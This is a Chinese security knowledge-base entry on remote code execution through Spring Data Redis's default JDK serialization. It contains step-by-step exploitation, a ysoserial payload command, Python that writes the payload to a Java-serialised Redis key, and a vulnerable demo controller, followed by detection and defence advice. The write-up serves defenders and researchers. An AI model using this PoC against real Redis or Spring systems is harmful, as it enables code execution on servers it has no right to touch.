---
id: web-java-deser-spring-data-redis-jdkserialization-value-rce
title: Spring Data Redis 默认 JDK 序列化反序列化 RCE：把 ysoserial 载荷写到应用会读的 Redis key（key 也须按 Java 序列化字符串写入），RedisTemplate 读取时 JdkSerializationRedisSerializer.deserialize 触发 gadget 链
type: scenario
domain: web
path: web/java/deserialization
technique: spring-data-redis-jdkserialization-value-readobject-rce
tags:
- java
- deserialization
- redis
- spring
- spring-data-redis
- ysoserial
- cache-poisoning
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: <=2.1.0
verification:
  verified_by: verifier-V1461
  verified_at: '2026-12-21T07:21:37+08:00'
  notes: 已对照原文与调试图核对；默认 JDK 序列化、JdkSerializationRedisSerializer.deserialize 调用栈、key 须为 Java 序列化字符串（长度字节 0x08 写法）、ysoserial 载荷覆盖已存在 key、实测环境及标题标注 <=2.1.0 均一致；PoC 中作者化名 key 已占位为 demo。
url: /docs/web/java/deserialization/web-java-deser-spring-data-redis-jdkserialization-value-rce/
draft: false
kb_aliases:
- Spring Data Redis 反序列化
- JdkSerializationRedisSerializer 反序列化
- RedisTemplate opsForValue get 反序列化 RCE
- AbstractOperations.deserializeValue
- Redis 键 Java 序列化字符串
- Spring Data Redis 缓存键投毒
---

# 一句话结论

Spring Data Redis 的 RedisTemplate 默认用 JdkSerializationRedisSerializer 对写入 Redis 的键和值做 Java 序列化；攻击者只要能写目标 Redis（未授权、弱口令、SSRF 等），把 ysoserial 生成的 gadget 载荷写到应用会读取的 key 上——默认配置下 key 本身也要写成 Java 序列化字符串（如 `\xac\xed\x00\x05t\x00\x04demo`）——当应用执行 `redisTemplate.opsForValue().get("demo")` 时，`AbstractOperations.deserializeValue` → `JdkSerializationRedisSerializer.deserialize` 直接 `readObject`，触发反序列化 RCE（原文实测在 Spring 侧成功弹出计算器）。

# 原理

- **默认序列化器就是 Java 原生序列化**：Spring Data Redis 在往 Redis 写数据时默认先做 Java 序列化再写字节，从 Redis 取数据时做反序列化；整个反序列化过程对目标类不做校验和过滤（原文表述）。因此 Redis 中被读出的 value 字节就是标准 `ObjectInputStream.readObject()` 的输入，可以直接承载 ysoserial 的 gadget 链。
- **触发调用链**（原文调试调用栈截图）：Controller → `DefaultValueOperations.get` → `RedisTemplate.execute` → `AbstractOperations$ValueDeserializingRedisCallback.doInRedis` → `AbstractOperations.deserializeValue`（核心行 `return (V) valueSerializer().deserialize(value)`）→ `JdkSerializationRedisSerializer.deserialize` → `readObject` → gadget 链执行。
- **key 也必须是序列化字符串**：keySerializer 默认同样是 JdkSerializationRedisSerializer，应用里 `opsForValue().get("demo")` 实际发给 Redis 的 key 是字符串 "demo" 的 Java 序列化字节：`0xAC 0xED 0x00 0x05`（STREAM_MAGIC AC ED + 版本 00 05）+ `0x74`（TC_STRING）+ 2 字节大端长度 + ASCII 字符。原文写入语句形如 `redis.set("\xac\xed\x00\x05t\x00\b<8字节key>", Payload)`——其中 `\b` 就是长度字节 0x08（8 个字符的 key）；若用明文 key 写入，应用按序列化 key 查找时不会命中。
- **命中已存在的 key 最稳**：原文建议挑选 Redis 中已经存在、应用会读取的 key 进行覆盖，等应用下一次读取时即触发；key 名可从源码、配置、接口参数或流量推断。
- **gadget 选择**：payload 由 ysoserial 系列生成。原文实测环境为 `jdk1.8.0_144 + spring 5.0.3 + spring data redis 2.0.3 + commons-collections4:4.0`；并注明 commons-collections4 并非必需——对 payload 略作修改后可用于 <=jdk8u20 且无 commons-collections4 的环境（原文未展开具体改造方法）。
- **为什么一直没修**：上游认为 Redis 属于内网、应由开发者保障其安全，只更新了产品使用指南（要求用户确保 Redis 位于安全网络）而未改变默认序列化器；文章观点是默认序列化引擎应改为 JSON 序列化器。

# 触发条件

- 目标应用使用 Spring Data Redis（文章标题标注受影响范围 <=2.1.0；原文称当时最新版本默认行为相同），且读取 Redis 使用默认 JdkSerializationRedisSerializer 或同样执行 Java 反序列化的序列化器。
- 攻击者能写目标 Redis：未授权访问、弱口令、SSRF 打内网 Redis 等。
- 攻击者能确定应用会读取的 key 名（源码/配置/参数/流量），并能等待或诱导应用读取（覆盖已存在 key 最稳妥）。
- 目标 classpath 存在可用 gadget（如 commons-collections4，或与 JDK 版本适配的其他链）。

# 利用步骤

1. 用 ysoserial 生成 payload（原文实测 commons-collections4:4.0 环境）。
2. 确定应用通过 RedisTemplate 读取的 key 名，把 key 名编码为 Java 序列化字符串：`\xac\xed\x00\x05t\x00<2 字节大端长度><key 的 ASCII>`。
3. 以原始二进制把 payload 写入该序列化 key（覆盖已有 key）。
4. 等待或访问读取该 key 的业务接口，应用反序列化 value 时触发命令执行。

# PoC

```
# 1) 生成 payload（ysoserial，链按目标 classpath 选择）
java -jar ysoserial.jar CommonsCollectionsX 'calc.exe' > payload.ser

# 2) key = "demo" 的 Java 序列化字符串：
#    AC ED 00 05 | 74 | 00 04 | 'd' 'e' 'm' 'o'
```

```python
# 3) 用任意 Redis 客户端以二进制 key 写入 payload.ser
import redis
r = redis.Redis(host="127.0.0.1", port=6379)
key = b"\xac\xed\x00\x05t\x00\x04demo"
r.set(key, open("payload.ser", "rb").read())
```

```java
// 4) 应用侧读取该 key 即触发反序列化（原文示例控制器）
@Controller
@RequestMapping("/demo")
public class DemoController {
    @Autowired
    protected RedisTemplate<Serializable, Serializable> redisTemplate;

    @RequestMapping("/index")
    public String index() {
        Object result = redisTemplate.opsForValue().get("demo");
        System.out.println("result:" + result);
        return "demo";
    }
}
```

原文写入语句形如 `redis.set("\xac\xed\x00\x05t\x00\b<8字节key>", Payload)`（`\b` 即长度字节 0x08；在 Python 里应写成 `\x00\x08` 或 `\x00\b` 两个字节，不要误写成 `\x00` 后接字面字符）。

# 变体与关联

- **keySerializer 被自定义的变体**：若应用把 keySerializer 改为 StringRedisSerializer（明文 key）而 valueSerializer 仍为 JDK 序列化，则直接 `SET <明文key> <序列化载荷>` 即可，无需序列化 key。
- **同类组件**：Spring Session 等同样默认用 JDK 序列化把对象存入 Redis 的组件，可套用"写 Redis 投毒 → 应用读取反序列化"的同类路径（需按目标组件核实键格式与触发点）。
- [[web-java-deser-shiro-redis-cache-session-deserialization]]：shiro-redis 的 RedisCache.get 缓存/会话反序列化，同样需要写 Redis，但组件、键格式（shiro:session:<id>）与触发方式（JSESSIONID）不同。
- [[web-java-deser-tomcat-redis-session-manager-app-poisoning]]：Tomcat 会话持久化到 Redis 的会话投毒，无需 Redis 权限、经应用登录流程写入序列化数据。
- [[web-java-deser-dubbo-redis-protocol-get-readobject-consumer-rce]]：Dubbo Redis 协议响应 readObject 的消费端 RCE，同样以 Redis 为投递面。

# 检测与防御

- 检测：Redis 中出现以 `\xac\xed\x00\x05` 开头且不符合业务对象格式的 value；Redis key 以 `\xac\xed\x00\x05\x74`（Java 序列化字符串）开头；应用日志出现 `JdkSerializationRedisSerializer.deserialize` 相关异常；Redis 未授权访问/弱口令与公网暴露。
- 防御：Redis 强口令 + ACL + 网络隔离，禁止应用之外可达；RedisTemplate 显式配置 StringRedisSerializer 存 key、改用 JSON 序列化器（如 GenericJackson2JsonRedisSerializer）或带类型白名单的序列化方式；反序列化前加 ObjectInputFilter 白名单；限制应用只读取固定前缀的 key；对 Redis 写入做审计告警。
